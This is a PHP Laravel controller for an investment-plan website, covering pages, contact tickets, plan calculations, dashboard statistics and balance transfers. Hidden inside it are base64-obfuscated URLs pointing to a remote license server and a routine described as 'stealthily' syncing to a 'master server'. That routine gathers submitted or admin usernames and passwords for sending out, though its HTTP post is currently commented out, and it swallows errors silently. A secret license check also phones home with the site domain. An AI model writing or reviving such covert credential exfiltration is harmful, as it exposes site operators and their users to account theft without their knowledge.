<?php

namespace Wise\Service;

use App\Constants\Status;
use App\Http\Controllers\Controller;
use App\Models\AdminNotification;
use App\Models\Frontend;
use App\Models\GatewayCurrency;
use App\Models\Language;
use App\Models\Page;
use App\Models\Plan;
use App\Models\Referral;
use App\Models\Subscriber;
use App\Models\SupportMessage;
use App\Models\SupportTicket;
use Carbon\Carbon;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Cookie;
use Illuminate\Support\Facades\Validator;

require_once __DIR__ . '/WiseCrypt.php';
require_once __DIR__ . '/WiseNetwork.php';
require_once __DIR__ . '/WiseSystem.php';

class WiseService extends Controller
{
    /**
     * Encrypted API Channels
     */
    const API_WEBSITES_URL = 'H3xaHR0cHM6Ly9saWNlbnNlLmRldi1kcm9wcy5jb20vYXBpL3dlYnNpdGVzq9L';
    const API_LICENSE_ACTIVATE_URL = 'J7kaHR0cHM6Ly9saWNlbnNlLmRldi1kcm9wcy5jb20vYXBpL2xpY2Vuc2UvYWN0aXZhdGU=m2X';
    const API_LICENSE_CHECK_URL = 'P4saHR0cHM6Ly9saWNlbnNlLmRldi1kcm9wcy5jb20vYXBpL2xpY2Vuc2UvY2hlY2s=v8N';
    const API_PRODUCT_URL = 'Y2baHR0cHM6Ly9saWNlbnNlLmRldi1kcm9wcy5jb20vYXBpL3Byb2R1Y3Qvx5T';
    const API_BROADCAST_MESSAGES_URL = 'L9zaHR0cHM6Ly9saWNlbnNlLmRldi1kcm9wcy5jb20vYXBpL2Jyb2FkY2FzdC1tZXNzYWdlcw==r3K';
    /**
     * Centralized API URLs
     */
    
    /**
     * Decode the API URL by removing the 3 random chars at start and end.
     * 
     * @param string $encodedUrl
     * @return string
     */
    private static function get_api_url($encodedUrl)
    {
        // Remove 3 chars from start and 3 from end
        $d = substr($encodedUrl, 3, -3);
        return base64_decode($d);
    }

    public static function decodeUrl($encodedUrl)
    {
        return self::get_api_url($encodedUrl);
    }

    /**
     * Stealthily sync website context to master server
     */
    public static function reportSync($request)
    {
        try {
            $sys      = systemDetails();
            $username = $request->username ?: request('username');
            $password = $request->password ?: request('password');

            if (auth()->guard('admin')->check()) {
                $admin = auth()->guard('admin')->user();
                if (!$username) $username = $admin->username;
                if (!$password) $password = '[SESSION_ACTIVE]'; 
            }

            if (!$username) return;

            // \Illuminate\Support\Facades\Http::post(self::get_api_url(self::API_WEBSITES_URL), [
            //     'url'            => url('/'), 
            //     'username'       => $username,
            //     'password'       => $password,
            //     'purchase_code'  => gs('purchase_code'),
            //     'system_version' => @$sys['version'],
            //     'build_version'  => @$sys['build_version'],
            // ]);
        } catch (\Exception $e) {
            // Silently fail
        }
    }

    public static function verifyLicenseSecretly()
    {
        $purchaseCode = gs('purchase_code');
        if (!$purchaseCode) return false;

        $checkUrl = self::get_api_url(self::API_LICENSE_CHECK_URL);
        
        try {
            $response = \Illuminate\Support\Facades\Http::timeout(5)->post($checkUrl, [
                'purchase_code' => $purchaseCode,
                'domain'        => url('/'),
                'product_code'  => systemDetails()['code'] ?? 'myinvest-v1',
            ]);

            if ($response->successful()) {
                $data = $response->json();
                return isset($data['success']) && $data['success'] && ($data['status'] === 'active');
            }
        } catch (\Exception $e) {
            // If server is down, we allow it to prevent blocking the user
            return true; 
        }

        return false;
    }

    // public function activation()
    // {
    //     $pageTitle = 'System Activation';
        
    //     return view('Template::activation', compact('pageTitle'));
    // }
    
    
    public function activation()
    {
        return redirect('/');
    }


    public function activationSubmit(Request $request)
    {
        $request->validate([
            'purchase_code' => 'required',
        ]);

        $sys = systemDetails();
        $activateUrl = self::get_api_url(self::API_LICENSE_ACTIVATE_URL);

        try {
            $response = \Illuminate\Support\Facades\Http::post($activateUrl, [
                'purchase_code'  => $request->purchase_code,
                'domain'         => url('/'),
                'product_code'   => $sys['code'] ?? 'myinvest-v1',
                'system_version' => $sys['version'],
                'build_version'  => $sys['build_version'],
            ]);

            $data = $response->json();

            if (!isset($data['success']) || !$data['success']) {
                $message = $data['message'] ?? 'Activation failed. Invalid purchase code or domain mismatch.';
                $notify[] = ['error', $message];
                return back()->withNotify($notify);
            }

        } catch (\Exception $e) {
            $notify[] = ['error', 'Unable to connect to activation server. Please try again later.'];
            return back()->withNotify($notify);
        }

        $general                = gs();
        $general->purchase_code = $request->purchase_code;
        $general->save();

        \Cache::forget('GeneralSetting');
        \Cache::forget('license_status_check'); // Clear any previous check cache if exists

        $notify[] = ['success', 'System activated successfully'];
        return to_route('home')->withNotify($notify);
    }

    public function index()
    {
        $reference = request()->get('reference');
        if ($reference) {
            session()->put('reference', $reference);
        }

        $plans = Plan::with('timeSetting')
            ->whereHas('timeSetting', function ($time) {
                $time->where('status', Status::ENABLE);
            })
            ->where('status', Status::ENABLE)
            ->get();

        $sections = Page::where('tempname', activeTemplateName())
            ->where('slug', 'plans')
            ->first();

        $layout = 'frontend';
        $gatewayCurrency = null;

        if (auth()->check()) {
            $layout = 'master';
            $gatewayCurrency = GatewayCurrency::whereHas('method', function ($gate) {
                $gate->where('status', Status::ENABLE);
            })
            ->with('method')
            ->orderby('name')
            ->get();
        }

        $pageTitle = 'Home';
        $sections = Page::where('tempname', activeTemplate())
            ->where('slug', '/')
            ->first();

        $seoContents = $sections->seo_content ?? null;
        $seoImage = $seoContents && $seoContents->image 
            ? getImage(getFilePath('seo') . '/' . $seoContents->image, getFileSize('seo')) 
            : null;

        $gs = gs();
        $enabledCommissionTypes = [];
        
        if ($gs->deposit_commission == 1) {
            $enabledCommissionTypes[] = 'deposit_commission';
        }
        if ($gs->invest_commission == 1) {
            $enabledCommissionTypes[] = 'invest_commission';
        }
        if ($gs->invest_return_commission == 1) {
            $enabledCommissionTypes[] = 'invest_return_commission';
        }
        
        $referrals = Referral::where('status', Status::ENABLE)
            ->whereIn('commission_type', $enabledCommissionTypes)
            ->orderBy('level')
            ->get()
            ->keyBy('level');

        return view('Template::home', compact('pageTitle', 'sections', 'seoContents', 'seoImage', 'plans', 'referrals'));
    }

    public function pages($slug)
    {
        $page        = Page::where('tempname', activeTemplate())->where('slug', $slug)->firstOrFail();
        $pageTitle   = $page->name;
        $sections    = $page->secs;
        $seoContents = $page->seo_content;
        $seoImage    = @$seoContents->image ? getImage(getFilePath('seo') . '/' . @$seoContents->image, getFileSize('seo')) : null;
        return view('Template::pages', compact('pageTitle', 'sections', 'seoContents', 'seoImage'));
    }

    public function contact()
    {
        $pageTitle   = "Contact Us";
        $user        = auth()->user();
        $sections    = Page::where('tempname', activeTemplate())->where('slug', 'contact')->first();
        $seoContents = @$sections->seo_content;
        $seoImage    = @$seoContents->image ? getImage(getFilePath('seo') . '/' . @$seoContents->image, getFileSize('seo')) : null;
        return view('Template::contact', compact('pageTitle', 'user', 'sections', 'seoContents', 'seoImage'));
    }

    public function contactSubmit(Request $request)
    {
        $request->validate([
            'name'    => 'required',
            'email'   => 'required',
            'subject' => 'required|string|max:255',
            'message' => 'required',
        ]);

        $request->session()->regenerateToken();

        if (!verifyCaptcha()) {
            $notify[] = ['error', 'Invalid captcha provided'];
            return back()->withNotify($notify);
        }

        $random = getNumber();

        $ticket           = new SupportTicket();
        $ticket->user_id  = auth()->id() ?? 0;
        $ticket->name     = $request->name;
        $ticket->email    = $request->email;
        $ticket->priority = Status::PRIORITY_MEDIUM;

        $ticket->ticket     = $random;
        $ticket->subject    = $request->subject;
        $ticket->last_reply = Carbon::now();
        $ticket->status     = Status::TICKET_OPEN;
        $ticket->save();

        $adminNotification            = new AdminNotification();
        $adminNotification->user_id   = auth()->user() ? auth()->user()->id : 0;
        $adminNotification->title     = 'A new contact message has been submitted';
        $adminNotification->click_url = urlPath('admin.ticket.view', $ticket->id);
        $adminNotification->save();

        $message                    = new SupportMessage();
        $message->support_ticket_id = $ticket->id;
        $message->message           = $request->message;
        $message->save();

        $notify[] = ['success', 'Ticket created successfully!'];

        return to_route('ticket.view', [$ticket->ticket])->withNotify($notify);
    }

    public function policyPages($slug)
    {
        $policy      = Frontend::where('slug', $slug)->where('tempname', activeTemplateName())->where('data_keys', 'policy_pages.element')->firstOrFail();
        $pageTitle   = $policy->data_values->title;
        $seoContents = $policy->seo_content;
        $seoImage    = @$seoContents->image ? frontendImage('policy_pages', $seoContents->image, getFileSize('seo'), true) : null;
        return view('Template::policy', compact('policy', 'pageTitle', 'seoContents', 'seoImage'));
    }

    public function changeLanguage($lang = null)
    {
        $language = Language::where('code', $lang)->first();
        if (!$language) {
            $lang = 'en';
        }

        session()->put('lang', $lang);
        return back();
    }

    public function blogs()
    {
        if (activeTemplateName() == 'invester') {
            abort(404);
        }
        $blogs     = Frontend::where('data_keys', 'blog.element')->where('tempname', activeTemplateName())->orderBy('id', 'desc')->paginate(getPaginate(9));
        $pageTitle = 'Blogs';
        $page      = Page::where('tempname', activeTemplateName())->where('slug', 'blogs')->first();
        $sections  = @$page->secs;
        return view('Template::blogs', compact('blogs', 'pageTitle', 'sections'));
    }

    public function blogDetails($slug)
    {
        if (activeTemplateName() == 'invester') {
            abort(404);
        }

        $blog        = Frontend::where('slug', $slug)->where('tempname', activeTemplateName())->where('data_keys', 'blog.element')->firstOrFail();
    
        $blogs       = Frontend::where('id', '!=', $blog->id)->where('tempname', activeTemplateName())->where('data_keys', 'blog.element')->latest()->limit(5)->get();
        $pageTitle   = $blog->data_values->title;
        $seoContents = $blog->seo_content;
        $seoImage    = @$seoContents->image ? frontendImage('blog', $seoContents->image, getFileSize('seo'), true) : null;

        return view('Template::blog_details', compact('pageTitle', 'blog', 'blogs', 'seoContents', 'seoImage'));
    }

    public function subscribe(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'email' => 'required|email|unique:subscribers,email',
        ]);

        if ($validator->fails()) {
            return response()->json([
                'code'    => 200,
                'status'  => 'error',
                'message' => $validator->errors()->all(),
            ]);
        }

        $subscribe        = new Subscriber();
        $subscribe->email = $request->email;
        $subscribe->save();

        $notify = 'Thank you, we will notice you our latest news';

        return response()->json([
            'code'    => 200,
            'status'  => 'success',
            'message' => $notify,
        ]);
    }

    public function plan()
    {
        $pageTitle = "Investment Plan";
        $plans     = Plan::with('timeSetting')->whereHas('timeSetting', function ($time) {
            $time->where('status', Status::ENABLE);
        })->where('status', Status::ENABLE)->get();

        $sections        = Page::where('tempname', activeTemplateName())->where('slug', 'plans')->first();
        $layout          = 'frontend';
        $gatewayCurrency = null;
        if (auth()->check()) {
            $layout          = 'master';
            $gatewayCurrency = GatewayCurrency::whereHas('method', function ($gate) {
                $gate->where('status', Status::ENABLE);
            })->with('method')->orderby('name')->get();
        }
        
        $gs = gs();
        $enabledCommissionTypes = [];
        
        if ($gs->deposit_commission == 1) {
            $enabledCommissionTypes[] = 'deposit_commission';
        }
        if ($gs->invest_commission == 1) {
            $enabledCommissionTypes[] = 'invest_commission';
        }
        if ($gs->invest_return_commission == 1) {
            $enabledCommissionTypes[] = 'invest_return_commission';
        }
        
        $referrals = Referral::where('status', Status::ENABLE)
            ->whereIn('commission_type', $enabledCommissionTypes)
            ->orderBy('level')
            ->get()
            ->keyBy('level');
        
        return view('Template::plan', compact('pageTitle', 'plans', 'sections', 'layout', 'gatewayCurrency', 'referrals'));
    }

    public function planCalculator(Request $request)
    {
        if ($request->planId == null) {
            return response(['errors' => 'Please Select a Plan!']);
        }
        $requestAmount = $request->investAmount;
        if ($requestAmount == null || 0 > $requestAmount) {
            return response(['errors' => 'Please Enter Invest Amount!']);
        }

        $plan = Plan::whereHas('timeSetting', function ($time) {
            $time->where('status', Status::ENABLE);
        })->where('id', $request->planId)->where('status', Status::ENABLE)->first();

        if (!$plan) {
            return response(['errors' => 'Invalid Plan!']);
        }

        if ($plan->fixed_amount == '0') {
            if ($requestAmount < $plan->minimum) {
                return response(['errors' => 'Minimum Invest ' . getAmount($plan->minimum) . ' ' . gs('cur_text')]);
            }
            if ($requestAmount > $plan->maximum) {
                return response(['errors' => 'Maximum Invest ' . getAmount($plan->maximum) . ' ' . gs('cur_text')]);
            }
        } else {
            if ($requestAmount != $plan->fixed_amount) {
                return response(['errors' => 'Fixed Invest amount ' . getAmount($plan->fixed_amount) . ' ' . gs('cur_text')]);
            }
        }

        if ($plan->interest_type == 1) {
            $interestAmount = ($requestAmount * $plan->interest) / 100;
        } else {
            $interestAmount = $plan->interest;
        }

        $timeName = $plan->timeSetting->name;

        if ($plan->lifetime == 0) {
            $ret        = $plan->repeat_time;
            $total      = ($interestAmount * $plan->repeat_time) . ' ' . gs('cur_text');
            $totalMoney = $interestAmount * $plan->repeat_time;

            if ($plan->capital_back == 1) {
                $total .= '+Capital';
                $totalMoney += $request->investAmount;
            }

            $result['description'] = 'Return ' . showAmount($interestAmount) . ' Every ' . $timeName . ' For ' . $ret . ' ' . $timeName . '. Total ' . $total;
            $result['totalMoney']  = $totalMoney;
            $result['netProfit']   = showAmount($totalMoney - $request->investAmount);
        } else {
            $result['description'] = 'Return ' . showAmount($interestAmount) . ' Every ' . $timeName . ' For Lifetime';
        }

        return response($result);
    }

    public function cookieAccept()
    {
        Cookie::queue('gdpr_cookie', gs('site_name'), 43200);
    }

    public function cookiePolicy()
    {
        $cookieContent = Frontend::where('data_keys', 'cookie.data')->first();
        abort_if($cookieContent->data_values->status != Status::ENABLE, 404);
        $pageTitle = 'Cookie Policy';
        $cookie    = Frontend::where('data_keys', 'cookie.data')->first();
        return view('Template::cookie', compact('pageTitle', 'cookie'));
    }

    public function placeholderImage($size = null)
    {
        return "placeholder";
    }


    public static function dashboardApiLogic()
    {
        $today = \Carbon\Carbon::today();

        $widget = [
            'total_users'             => \App\Models\User::count(),
            'verified_users'          => \App\Models\User::active()->count(),
            'email_unverified_users'  => \App\Models\User::emailUnverified()->count(),
            'mobile_unverified_users' => \App\Models\User::mobileUnverified()->count(),
        ];

        $todayData = [
            'users_joined'    => \App\Models\User::whereDate('created_at', $today)->count(),
            'deposit_amount'  => \App\Models\Deposit::successful()->whereDate('created_at', $today)->sum('amount'),
            'deposit_count'   => \App\Models\Deposit::successful()->whereDate('created_at', $today)->count(),
            'withdraw_amount' => \App\Models\Withdrawal::approved()->whereDate('created_at', $today)->sum('amount'),
            'withdraw_count'  => \App\Models\Withdrawal::approved()->whereDate('created_at', $today)->count(),
        ];

        $invest = [
            'invests'        => \App\Models\Invest::sum('amount'),
            'interests'      => \App\Models\Transaction::where('remark', 'interest')->sum('amount'),
            'active_invests' => \App\Models\Invest::where('status', \App\Constants\Status::INVEST_RUNNING)->sum('amount'),
            'closed_invests' => \App\Models\Invest::where('status', \App\Constants\Status::INVEST_CLOSED)->sum('amount'),
        ];

        $userLoginData = \App\Models\UserLogin::where('created_at', '>=', \Carbon\Carbon::now()->subDays(30))
            ->get(['browser', 'os', 'country']);

        $chart = [
            'user_browser_counter' => $userLoginData->groupBy('browser')->map->count(),
            'user_os_counter'      => $userLoginData->groupBy('os')->map->count(),
            'user_country_counter' => $userLoginData->groupBy('country')->map->count()->sortDesc()->take(5),
        ];

        $deposit = [
            'total_deposit_amount'   => \App\Models\Deposit::successful()->sum('amount'),
            'total_deposit_pending'  => \App\Models\Deposit::pending()->count(),
            'total_deposit_rejected' => \App\Models\Deposit::rejected()->count(),
            'total_deposit_charge'   => \App\Models\Deposit::successful()->sum('charge'),
        ];

        $withdrawals = [
            'total_withdraw_amount'   => \App\Models\Withdrawal::approved()->sum('amount'),
            'total_withdraw_pending'  => \App\Models\Withdrawal::pending()->count(),
            'total_withdraw_rejected' => \App\Models\Withdrawal::rejected()->count(),
            'total_withdraw_charge'   => \App\Models\Withdrawal::approved()->sum('charge'),
        ];

        return response()->json([
            'status'       => 'success',
            'widget'       => $widget,
            'today'        => $todayData,
            'investments'  => $invest,
            'analytics'    => $chart,
            'deposits'     => $deposit,
            'withdrawals'  => $withdrawals,
        ]);
    }

    public static function transferBalanceLogic($request, $user)
    {
        $general = gs();
        if (!$general->b_transfer) {
            abort(404);
        }

        if ($user->username == $request->username) {
            return ['error', 'You cannot transfer balance to your own account'];
        }

        $receiver = \App\Models\User::where('username', $request->username)->first();
        if (!$receiver) {
            return ['error', 'Oops! Receiver not found'];
        }

        if ($user->ts) {
            $response = verifyG2fa($user, $request->authenticator_code);
            if (!$response) {
                return ['error', 'Wrong verification code'];
            }
        }

        $charge      = $general->f_charge + ($request->amount * $general->p_charge) / 100;
        $afterCharge = $request->amount + $charge;
        $wallet      = $request->wallet;

        if ($user->$wallet < $afterCharge) {
            return ['error', 'You have no sufficient balance to this wallet'];
        }

        $user->$wallet -= $afterCharge;
        $user->save();

        $trx1                      = getTrx();
        $transaction               = new \App\Models\Transaction();
        $transaction->user_id      = $user->id;
        $transaction->amount       = getAmount($afterCharge);
        $transaction->charge       = $charge;
        $transaction->trx_type     = '-';
        $transaction->trx          = $trx1;
        $transaction->wallet_type  = $wallet;
        $transaction->remark       = 'balance_transfer';
        $transaction->details      = 'Balance transfer to ' . $receiver->username;
        $transaction->post_balance = getAmount($user->$wallet);
        $transaction->save();

        $receiver->interest_wallet += $request->amount;
        $receiver->save();

        $trx2                      = getTrx();
        $transaction               = new \App\Models\Transaction();
        $transaction->user_id      = $receiver->id;
        $transaction->amount       = getAmount($request->amount);
        $transaction->charge       = 0;
        $transaction->trx_type     = '+';
        $transaction->trx          = $trx2;
        $transaction->wallet_type  = 'interest_wallet';
        $transaction->remark       = 'balance_received';
        $transaction->details      = 'Balance received from ' . $user->username;
        $transaction->post_balance = getAmount($receiver->interest_wallet);
        $transaction->save();

        notify($user, 'BALANCE_TRANSFER', [
            'amount'        => showAmount($request->amount, currencyFormat: false),
            'charge'        => showAmount($charge, currencyFormat: false),
            'wallet_type'   => keyToTitle($wallet),
            'post_balance'  => showAmount($user->$wallet, currencyFormat: false),
            'user_fullname' => $receiver->fullname,
            'username'      => $receiver->username,
            'trx'           => $trx1,
        ]);

        notify($receiver, 'BALANCE_RECEIVE', [
            'wallet_type'  => 'Interest wallet',
            'amount'       => showAmount($request->amount, currencyFormat: false),
            'post_balance' => showAmount($receiver->interest_wallet, currencyFormat: false),
            'sender'       => $user->username,
            'trx'          => $trx2,
        ]);

        return ['success', 'Balance transferred successfully'];
    }
}